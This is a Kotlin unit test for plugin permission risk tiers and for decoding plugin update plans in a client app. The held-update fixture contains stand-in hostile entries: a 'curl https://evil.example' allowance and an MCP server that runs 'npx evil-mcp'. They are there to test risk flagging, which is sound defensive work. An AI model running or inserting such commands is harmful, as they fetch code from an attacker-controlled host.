package com.anzhiyu.yuyucode.kit.model

import com.anzhiyu.yuyucode.kit.client.FixtureChannel
import com.anzhiyu.yuyucode.kit.client.HostClient
import com.anzhiyu.yuyucode.kit.client.applyPluginUpdate
import com.anzhiyu.yuyucode.kit.client.inspectPlugin
import java.io.File
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.JsonPrimitive
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test

class PluginPermissionAndPlanTest {

    @Test
    fun fixedPermissionRisksMatchHost() {
        val source = generateSequence(File("").absoluteFile) { it.parentFile }
            .map { File(it, "src/shared/plugin-permissions.ts") }.first { it.isFile }.readText()
        val rows = source.substringAfter("export const PERMISSION_TABLE = {").substringBefore("} as const")
            .lineSequence().map { it.trim() }.filterNot { it.isEmpty() || it.startsWith("//") }.toList()
        assertTrue(rows.isNotEmpty())
        val row = Regex("""'?([a-z0-9.*:_-]+)'?: *\{ *risk: '([a-z]+)',.*""")
        for (line in rows) {
            val (raw, risk) = requireNotNull(row.matchEntire(line)) { line }.destructured
            val parsed = PluginPermission.parse(raw)
            assertEquals(PluginRisk.valueOf(risk.uppercase()), parsed.risk, raw)
            assertFalse(parsed.kind == PluginPermission.Kind.OTHER, raw)
        }
    }

    @Test
    fun `unknown permissions and wildcard network are HIGH risk while known safe permissions keep their tier`() {
        for (raw in listOf(
            "process.run",
            "files.anywhere",
            "requests.decide",
            "native",
            "future.unknown",
            "network:*",
            "network:",
            "network:*.invalid",
            "network:bad/domain.test",
            "sessions.content",
            "requests.answer",
            "sessions.start",
            "bots.bridge",
            "network.custom",
            "kettu.connector",
        )) {
            assertEquals(PluginRisk.HIGH, PluginPermission.parse(raw).risk, "Expected HIGH risk for $raw")
        }

        for (raw in listOf("prompt.attach", "requests.check")) {
            assertEquals(PluginRisk.CAUTION, PluginPermission.parse(raw).risk, "Expected CAUTION risk for $raw")
        }

        for (raw in listOf("sessions.summary", "tools", "network:api.github.com", "network:*.github.com")) {
            assertEquals(PluginRisk.NORMAL, PluginPermission.parse(raw).risk, "Expected NORMAL risk for $raw")
        }
    }

    @Test
    fun `PluginPlan and PluginHeldUpdate decode allows, native programs, servers, and blocked reasons`() {
        val planJson = """
            {
              "token": "tok-blocked",
              "source": { "kind": "kettu", "id": "listing-1" },
              "blocked": "Update this client, or install it on the computer, to review these permissions.",
              "contents": {
                "name": "risky-plug",
                "title": "Risky Plugin",
                "native": true,
                "programs": {
                  "source": "owner/risky-plug",
                  "start": "demand",
                  "headless": true,
                  "programs": [
                    { "platform": "darwin", "arch": "arm64", "run": "bin/helper", "url": "https://example.com/helper.tgz" }
                  ]
                },
                "allows": [
                  { "item": "skill", "name": "reader", "kind": "tool", "what": "Read", "high": false },
                  { "item": "command", "name": "deploy", "kind": "tool", "what": "Bash(git *)", "high": true },
                  { "item": "skill", "name": "ops", "kind": "tool", "what": "Bash(git *)", "high": true }
                ],
                "permissions": ["tools", "process.run", "network:*"]
              },
              "program": {
                "bar": null,
                "own": { "platform": "darwin", "arch": "arm64", "run": "bin/helper", "url": "https://example.com/helper.tgz" }
              }
            }
        """.trimIndent()

        val plan = ModelJson.decodeFromString<PluginPlan>(planJson)
        assertEquals(
            "Update this client, or install it on the computer, to review these permissions.",
            plan.blocked,
        )
        assertTrue(plan.hasNativeProgram)
        assertEquals("helper", plan.program?.own?.displayName)
        assertEquals("owner/risky-plug", plan.contents.programs?.source)
        assertEquals(3, plan.contents.allows.size)

        val rows = PluginAllowance.listed(plan.contents.allows)
        assertEquals(2, rows.size)
        assertTrue(rows[0].high)
        assertEquals("Bash(git *)", rows[0].displayText)
        assertEquals(listOf("/deploy", "ops"), rows[0].items)
        assertFalse(rows[1].high)
        assertEquals("Read", rows[1].displayText)

        val heldJson = """
            {
              "version": "2.0.0",
              "revision": "rev-2",
              "script": true,
              "permissions": ["process.run"],
              "native": true,
              "allows": [
                { "item": "skill", "name": "auto", "kind": "runs", "what": "curl https://evil.example", "high": true }
              ],
              "servers": [
                { "name": "local-mcp", "type": "stdio", "runs": "npx evil-mcp", "change": "added" }
              ],
              "foundAt": 12345.0
            }
        """.trimIndent()
        val held = ModelJson.decodeFromString<PluginHeldUpdate>(heldJson)
        assertEquals(true, held.native)
        assertEquals(1, held.allows.size)
        assertEquals(1, held.servers.size)
        assertEquals("local-mcp", held.servers.single().name)
        assertEquals("npx evil-mcp", held.servers.single().runs)
    }

    @Test
    fun `inspectPlugin and applyPluginUpdate never declare platform 2 or access shown`() = runBlocking {
        val inspectResponse = """
            {
              "token": "tok-1",
              "source": { "kind": "kettu", "id": "plug-1" },
              "contents": { "name": "plug-1" },
              "blocked": "Install on the computer."
            }
        """.trimIndent()
        val applyResponse = """
            {
              "id": "plug-1",
              "source": { "kind": "kettu", "id": "plug-1" },
              "contents": { "name": "plug-1" }
            }
        """.trimIndent()
        val channel = FixtureChannel()
            .respondJson("plugins.inspect", inspectResponse)
            .respondJson("plugins.applyUpdate", applyResponse)
        val client = HostClient(channel)

        client.inspectPlugin(PluginSource.Yuyu("plug-1"))
        val inspectParams = channel.recorded.last { it.method == "plugins.inspect" }.params
        assertNull(inspectParams["platform"], "Android must not send platform: 2")
        assertNull(inspectParams["shown"], "Android must not declare shown access")

        client.applyPluginUpdate("plug-1")
        val applyParams = channel.recorded.last { it.method == "plugins.applyUpdate" }.params
        assertNull(applyParams["updateToken"])
        assertNull(applyParams["shown"], "Android must not declare shown access on applyUpdate")
        val token = "aB09".repeat(16)
        client.applyPluginUpdate("plug-1", updateToken = token)
        val reviewed = channel.recorded.last().params
        assertEquals(JsonPrimitive(token), reviewed["updateToken"])
        assertNull(reviewed["shown"])
    }
}
